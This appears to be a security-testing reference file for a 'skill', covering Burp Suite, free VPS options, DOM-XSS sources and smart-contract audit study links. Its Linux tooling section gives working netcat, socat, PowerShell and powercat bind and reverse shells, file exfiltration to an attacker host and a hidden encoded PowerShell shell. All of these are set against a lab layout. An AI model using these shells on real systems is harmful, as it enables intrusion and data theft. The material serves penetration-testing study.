# Miscellaneous Operator Reference (Infra, Tooling, AppSec Concepts)

This file is a grab-bag reference for the sec-88 skill covering tooling and concepts that don't fit a single vuln-class hunt: Web3/smart-contract audit learning paths, the thin-vs-thick client AppSec distinction, Burp Suite Intruder/extension/Collaborator cheatsheets, free VPS/compute options for OOB infra, Linux/Windows shell + file-transfer + sniffing one-liners, pulling Go tools from private GitHub repos via PAT, and the JavaScript `window.location` source map for DOM-XSS/open-redirect hunting. Read it when standing up callback/recon infra, setting up Burp, building shells in a lab/post-exploit context, or mapping DOM-XSS tainted sources.

## Contents
- Web3 / Smart-Contract Security Auditor Roadmap
- Thin Client vs. Thick Client (Desktop AppSec)
- Burp Suite (Intruder types, extensions, Collaborator, scope)
- VPS / Free Compute for Bug Bounty Infra
- Linux Tooling — Shells, File Transfer, Sniffing
- Install Go Tools from Private GitHub Repos (PAT)
- JavaScript `window.location` Object (DOM XSS / Open-Redirect Source Mapping)

---

## Web3 / Smart-Contract Security Auditor Roadmap

Self-study path to smart-contract auditing (SolidityScan co-founder).

- **Fundamentals**: Read the Ethereum white paper + `ethereumbook` (https://github.com/ethereumbook/ethereumbook), https://ethereum.org/en/whitepaper/
- **Learn Solidity**: https://cryptozombies.io/ (basics, gamified), https://solidity-by-example.org/ (in-depth)
- **Bug catalogue**: SWC Registry — https://swcregistry.io/ (study known smart-contract bug classes with examples)
- **CTF practice** (try solo first, repeat each 2–3x):
  - Ethernaut — https://ethernaut.openzeppelin.com/ ; solutions: https://blog.dixitaditya.com/series/ethernaut
  - Damn Vulnerable DeFi — https://www.damnvulnerabledefi.xyz/ ; solutions: https://blog.dixitaditya.com/series/damn-vulnerable-defi
- **Real bug corpus / reports**:
  - Code4rena reports — https://code4rena.com/reports
  - CredShields audit reports — https://github.com/Credshields/Audit-Reports/
  - SolidityScan hack blogs — https://blog.solidityscan.com/
- **Earn / hunt**: Code4rena contests — https://code4rena.com/ ; Immunefi — https://immunefi.com/

---

## Thin Client vs. Thick Client (Desktop AppSec)

Key distinction for attack-surface selection: where processing and data validation happen.

- **Thin client**: relies on server-side processing; minimal local logic; needs constant network. Examples: browser web apps (Gmail, Google Docs), remote desktop (Citrix, MS Remote Desktop). Generally **more secure** (smaller local attack surface). Data validation is **server-side**.
- **Thick client**: significant local processing + local storage; can run offline. Examples: desktop apps (Word, Photoshop), native mobile apps (Instagram, games). Generally **less secure** / more threats. Data validation is **client-side** → primary attack target.

| Characteristic | Thin Client | Thick Client |
|---|---|---|
| Datastore | Server storage | Local storage |
| Network latency | Needs fast network | Tolerates slow network |
| Offline | Not possible | Possible |
| Data validation | Server-side | **Client-side** |
| Local resources | Less | More |
| Security | More secure | **Less secure** |

- **Pentest takeaway**: Web apps ≈ thin clients (hit the server). Desktop/mobile ≈ thick clients — client-side data validation means logic/auth checks can be bypassed locally; inspect local storage, intercept the client↔server channel, and tamper with client-trusted values.

---

## Burp Suite

- Requires Burp **≥ 1.7.36**.

### Intruder Attack Types
| Type | Behavior |
|---|---|
| **Sniper** | One payload list, one position at a time (single set) |
| **Battering Ram** | One payload list, same payload into **all** positions simultaneously |
| **Pitchfork** | Each position gets its **own** payload list, iterated in parallel (1:1) |
| **Cluster Bomb** | Multiple lists tested in **all combinations** across positions |

### Recommended Extensions
- **Software Vulnerability Scanner** — CVE detection
- **Retire.js** — vulnerable jQuery/JS library detection
- **JSON Web Token / JWT Editor** — JWT testing
- **Param Miner** — hidden params + web cache poisoning
- **Decoder Improved**
- **Autorize** — access-control / authz testing
- **Backslash Powered Scanner** — advanced payload probing
- **Google Authenticator** — automate 2FA codes
- **Java Serial Killer** — Java deserialization payloads
- **Handy Collaborator** — out-of-band requests
- **HUNT Suite** — parameter→vuln mapping
- **J2EEScan** — Java app scanning
- **Logger++** — comprehensive logging
- **SAML Editor / Encoder-Decoder / Raider** — SAML testing
- **WSDLER / WSDL Wizard** — web-service automation

### Collaborator & Scope
- **Burp Collaborator**: detects blind/OOB vulns (blind SQLi, XML injection, blind XSS, SSRF) via a dedicated Collaborator domain that reports external service interactions.
- **Scope**: use advanced scope controls with target **name strings** (substrings, not just full FQDNs) to filter Site Map to in-scope items.

---

## VPS / Free Compute for Bug Bounty Infra

Use for OOB callback listeners, recon boxes, and persistent tooling:
- **GitHub Codespaces** — https://docs.github.com/en/codespaces (configurable dev container)
- **Google Cloud** — Free Tier https://cloud.google.com/free ; Students https://cloud.google.com/edu/ ; Compute Engine VMs
- **SEGFAULT** — student dev program, free resources — https://segfault.in/
- **DigitalOcean** — Droplets (VPS); $100 student credit — https://www.digitalocean.com/education/
- **Microsoft Azure** — $100 student credit — https://azure.microsoft.com/en-us/free/students/

---

## Linux Tooling — Shells, File Transfer, Sniffing

Lab layout: attacker `192.168.10.51`, victim Linux `192.168.10.52`, victim Windows `192.168.10.50`.

### Connect to a port (nc / socat)
```bash
# netcat
nc -nv 192.168.10.52 4444        # attacker connect
nc -nlvp 4444                    # victim listen

# socat
socat -dd - tcp4:192.168.10.52:4444          # attacker
socat -ddd tcp4-listen:4444 stdout           # victim
```

### Transfer a file (nc / socat)
```bash
# netcat
nc -nlvp 4444 < ~/Desktop/file         # victim sends
nc -nv 192.168.10.52 4444 > abc        # client receives

# socat
socat tcp4:192.168.10.52:4444 file:abc.txt,create        # client
socat tcp4-listen:4444,fork file:~/Desktop/file.txt       # server
```

### Bind shell (execute command)
```bash
# netcat
nc -nlvp 4444 -e /bin/bash       # victim
nc -nv 192.168.10.52 4444        # client

# socat
socat tcp4-listen:4445,fork exec:/bin/bash   # victim
socat tcp4:192.168.10.52:4445 stdout         # client

# socat ENCRYPTED bind shell
socat -d -d -d OPENSSL-LISTEN:4444,cert=bind_shell.pem,verify=0,fork EXEC:/bin/bash   # victim
socat - OPENSSL:<IP_VICTIM>:4444,verify=0                                             # attacker
```

### Reverse shell
```bash
# netcat
nc -nv <IP> 44444 -e /bin/bash   # victim
nc -nlvp 4444                    # attacker

# socat
socat -d -d -d TCP4:<IP_ATTACKER>:4444 EXEC:/bin/bash   # victim
socat -d -d -d TCP4-LISTEN:4444                          # attacker
```

### PowerShell payloads (Windows victim)
```powershell
# Receive file via HTTP (run a python http.server on attacker)
powershell -c "(new-object System.Net.WebClient).DownloadFile('http://192.168.10.51:8000/amr.txt','C:\Users\victim\Desktop\amr2.txt')"
```
```powershell
# Bind shell (listener on victim)
powershell -c "$listener = New-Object System.Net.Sockets.TcpListener('0.0.0.0',4444);$listener.start();$client = $listener.AcceptTcpClient();$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close();$listener.Stop()"
# attacker: nc -nv 192.168.10.50 4444
```
```powershell
# Reverse shell (connect back to attacker; change IP/port)
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('192.168.10.51',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String ); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
# attacker: nc -nlvp 4444
```

### Powercat (Windows)
```powershell
powercat -l -p 4444 -e cmd.exe                # bind shell on victim  (attacker: nc -nv 192.168.10.50 4444)
powercat -c 192.168.10.51 -p 4444 -e cmd.exe  # reverse shell to attacker (attacker: nc -nlvp 4444)
powercat -c 192.168.10.51 -p 8000 -i C:\Users\victim\Desktop\amr2.ps  # exfil file (attacker: nc -nlvp 8000 > out.txt)
```

### Encoded reverse shell (python `reversesg.py`)
```bash
./reversesg.py 192.168.10.51 4444
# generates: powershell -NoP -NonI -W Hidden -Exec Bypass -e JABjAGwAaQBlAG4AdAAg...  (base64 reverse shell)
```

### Cleartext-protocol sniffing (Wireshark / tcpdump)
```bash
netstat -tulpn | grep :21        # check listening ports
sudo apt install vsftpd          # install FTP server
/etc/init.d/vsftpd start         # or: sudo systemctl start vsftpd
ftp <IP>                         # connect (creds sent in cleartext)
```
- Wireshark: set filter `ftp` → **Follow TCP Stream** → creds visible unencrypted → save as `file.pcapng`. Display-filter ref: https://wiki.wireshark.org/DisplayFilters
- Replay capture with tcpdump: `sudo tcpdump -r file.pcapng` ; filtering ref: https://www.redhat.com/sysadmin/filtering-tcpdump

---

## Install Go Tools from Private GitHub Repos (PAT)

For pulling private recon tooling via `go install`. Needs a GitHub **PAT with `repo` scope** and Go ≥ 1.22.3.

```sh
# 1. Store creds in .netrc
echo "machine github.com login YOUR_GITHUB_USERNAME password ${GITHUB_TOKEN}" > ~/.netrc
chmod 600 ~/.netrc

# 2. Env vars
export GIT_TERMINAL_PROMPT=1
export GITHUB_TOKEN=YOUR_GITHUB_TOKEN

# 3. Bypass module proxy for private repos
export GOPRIVATE=github.com/YOUR_USERNAME/*

# 4. Force git to inject the token in HTTPS URLs
git config --global url."https://YOUR_GITHUB_USERNAME:${GITHUB_TOKEN}@github.com/".insteadOf "https://github.com/"

# 5. Disable Go proxy temporarily (avoids proxy auth failures)
export GOPROXY=direct

# 6. Install
go install github.com/YOUR_USERNAME/YOUR_REPOSITORY/cmd/YOUR_MODULE@latest
```
**Gotchas**: confirm token has `repo` scope; double-check repo path + module version; ensure network reaches github.com.

---

## JavaScript `window.location` Object (DOM XSS / Open-Redirect Source Mapping)

These properties are common **tainted sources** for DOM-based XSS and open redirects — trace them to sinks (`innerHTML`, `eval`, `location.assign/replace`, `document.write`).

| Property | Returns | Example |
|---|---|---|
| `.hash` | Anchor incl. `#` | `#section1` |
| `.href` | Full URL | `https://www.example.com/page?query=123#section1` |
| `.protocol` | Scheme incl. `:` | `https:` |
| `.host` | hostname + port | `www.example.com:80` |
| `.hostname` | domain only | `www.example.com` |
| `.port` | port number | `80` |
| `.pathname` | path | `/page` |
| `.search` | query string incl. `?` | `?query=123` |

Methods (redirect sinks):
- `window.location.assign(url)` — loads URL, **adds** history entry
- `window.location.replace(url)` — loads URL, **no** history entry (common in stealthy open-redirect chains)
- `window.location.reload(forceReload)` — `reload()` from cache, `reload(true)` from server

**Hunting note**: `.hash` and `.search` are attacker-controllable without a server round-trip → prime DOM-XSS sources; `.href`/`.hostname` feed redirect and same-origin/CORS checks that can be bypassed with parser tricks.
